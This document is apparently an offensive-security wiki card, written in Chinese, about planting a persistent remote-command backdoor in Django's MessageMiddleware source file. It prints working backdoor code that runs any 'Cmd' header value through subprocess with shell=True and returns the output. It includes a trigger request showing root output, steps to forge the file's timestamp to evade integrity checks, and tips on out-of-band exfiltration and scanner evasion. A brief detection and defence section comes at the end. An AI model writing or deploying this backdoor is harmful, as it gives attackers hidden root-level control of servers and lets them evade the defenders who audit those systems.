---
id: web-python-framework-django-middleware-http-cmd-backdoor
title: Django 中间件源码植入 HTTP 头命令后门：改 MessageMiddleware 实现隐蔽驻留
type: scenario
domain: web
path: web/python/framework
technique: django-middleware-source-backdoor-http-header-cmd
aliases:
- Django 中间件后门
- MessageMiddleware 后门
- HTTP_CMD 后门
- Django webshell 驻留
- site-packages 源码后门
- Cmd 请求头命令执行
tags:
- web
- python
- django
- middleware
- backdoor
- persistence
- subprocess
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V803
  verified_at: '2026-11-15T06:16:26+08:00'
  notes: '已对照原文与全部7张图片核对：图03 默认 MIDDLEWARE 列表、图04 原始 MessageMiddleware、图05/06 植入代码（HTTP_CMD、subprocess.Popen shell=True、HttpResponse 回显、print Django-shell working）、图07 GET /app1/incidents/202107220370 + Cmd: id 返回 uid=0(root) 均与卡一致；uwsgi 重启/runserver 免重启与「伪装文件时间」细节与原文一致。dedup 候选均为 Django 漏洞链或 FastAPI/Flask 内存马，非同链；dedup_review 成立。原文未标注 Django/组件版本，affected_versions 留空正确；未实际复现。'
---

## 一句话结论

拿到 Django 应用的文件写权限后，不新增中间件、不改 settings，只在默认启用的 `django.contrib.messages.middleware.MessageMiddleware` 的 `process_response` 里加几行：读取请求头 `Cmd`（即 `request.META["HTTP_CMD"]`），用 `subprocess.Popen(cmd, shell=True)` 执行并返回输出，就得到一个每次请求触发、带命令回显的隐蔽后门；服务重载后仍在，修改文件时间即可进一步伪装。

## 原理

- Django 的 `MIDDLEWARE` 列表在默认项目中已注册安全、会话、CSRF、认证、消息等中间件；修改 site-packages 中**已有**中间件的源文件，比新建文件或改 settings 更隐蔽——`INSTALLED_APPS`、`MIDDLEWARE`、import 路径、项目代码都不变，文件本身又属于第三方依赖，日常审计容易忽略。
- `process_response(self, request, response)` 在每次响应阶段被调用，同时持有 request 与 response；把后门逻辑插在这里，任何经过该中间件的请求都能触发，且可以在返回前把命令输出替换进响应。
- Django 会把 HTTP 请求头转成 `META` 键：`Cmd: id` 变成 `request.META["HTTP_CMD"]`。用 `subprocess.Popen(cmd, shell=True, stdout=subprocess.PIPE, stderr=subprocess.STDOUT)` 执行，`ret.stdout.read()` 读取输出，构造 `HttpResponse(cmd + ":\r\n" + 输出)` 返回，即实现带回显的命令执行。
- 生效时机：runserver 或 uwsgi 配置了 `py-autoreload` 时改文件即生效；否则 reload/restart uwsgi。修改后用 `touch -r` 参照同目录正常文件伪装 mtime，可降低文件完整性巡检的发现概率。
- 局限：升级依赖、重装 site-packages 或重建容器会覆盖改动；基于文件哈希的完整性监控能发现；进程重启后需要重新植入（与内存马不同，这是磁盘驻留）。

## 触发条件

- 攻击者已获得 Django 项目/服务器文件写权限（webshell、上传、命令执行、配置错误写入等）。
- 目标使用默认 `MIDDLEWARE` 配置并启用 MessageMiddleware（Django 默认项目即启用），或任意默认中间件文件可写。
- 能触发服务重载（uwsgi reload/restart，或 runserver/autoreload）。
- Python 进程有执行系统命令的权限（原文以 root 运行，回显 `uid=0(root)`），且攻击者可发送自定义 HTTP 头。

## 利用步骤

1. 定位依赖路径：`/usr/local/lib/python3.7/site-packages/django/contrib/messages/middleware.py`（版本不同路径略有差异），确认进程以可写权限加载。
2. 修改 `process_response`：新增 `from django.http import HttpResponse`、`import subprocess`，读取 `request.META.get("HTTP_CMD")`，非空时 `subprocess.Popen(cmd, shell=True, ...)` 执行并返回输出；保留原有的 messages 存储逻辑。
3. 让改动生效：uwsgi 执行 reload/restart，或依赖 `py-autoreload`/runserver 自动重载。
4. 发送带 `Cmd` 头的请求验证：`GET /app1/incidents/... HTTP/1.1` 加 `Cmd: id`，响应体出现 `uid=0(root) gid=0(root) ...`。
5. 伪装时间：`touch -r <同目录正常文件> middleware.py`，使修改时间与依赖包内其他文件一致。
6. 后续把 `id` 换成任意命令；如需更隐蔽可加鉴权头/加密输出，或改用不显眼的响应字段。

## PoC

修改后的关键代码（原文）：

```python
from django.http import HttpResponse
import subprocess

class MessageMiddleware(MiddlewareMixin):
    def process_request(self, request):
        request._messages = default_storage(request)

    def process_response(self, request, response):
        print("Django-shell working")
        cmd = request.META.get("HTTP_CMD")
        if cmd:
            ret = subprocess.Popen(cmd, shell=True, stdout=subprocess.PIPE, stderr=subprocess.STDOUT)
            response = HttpResponse(cmd + ":\r\n" + str(ret.stdout.read()))
        if hasattr(request, "_messages"):
            unstored_messages = request._messages.update(response)
            if unstored_messages and settings.DEBUG:
                raise ValueError('Not all temporary messages could be stored.')
        return response
```

触发：

```http
GET /app1/incidents/202107220370 HTTP/1.1
Host: target
Cmd: id
```

响应体：

```text
id:
b'uid=0(root) gid=0(root) groups=0(root) ...'
```

## 变体与关联

- 换其他默认中间件（SecurityMiddleware/CommonMiddleware/AuthenticationMiddleware）或在 `settings.py`、`wsgi.py`、`asgi.py` 中注入，思路相同；改依赖源码比新增文件更不容易被路由/配置审查发现。
- 无回显场景可让命令结果通过 DNS/HTTP 外带；加 `X-Token` 鉴权或加密输出可降低被扫描器触发的噪声。
- 与 [[web-python-framework-fastapi-gc-asgi-middleware-memshell]]、[[web-python-framework-flask-error-handler-404-rc4-backdoor]] 等内存马的区别：本卡是磁盘文件驻留、重启后无需重新注入，但会被依赖升级覆盖；内存马不落盘、重启即失效。
- 其他语言同类：Java Servlet/Filter 内存马、PHP 404 页伪装后门见 [[pentest-persistence-php-404-page-disguised-preg-replace-backdoor]]。
- 与 [[web-python-django-login-eval-base64-user-input-rce]] 的区别：后者是应用层输入进入 eval 的漏洞，本卡是拿到写权限后的持久化后门。

## 检测与防御

- 检测：对 site-packages 做文件哈希/完整性监控（FIM），比对官方包校验和；监控 Django 中间件文件被修改或 `mtime` 与其他依赖不一致；日志中出现 `HTTP_CMD`/`Cmd` 头或含命令输出的异常响应。
- 检测：Web 进程出现 `subprocess`/`/bin/sh` 子进程及 `id`、`whoami` 等命令；响应体出现 `uid=`、`groups=` 等命令输出。
- 防御：Web 容器不可变/只读根文件系统，依赖目录禁止运行期写入；以最小权限账户运行 Web 进程；部署后定期校验依赖完整性；重装/升级依赖时从可信源重新拉取。
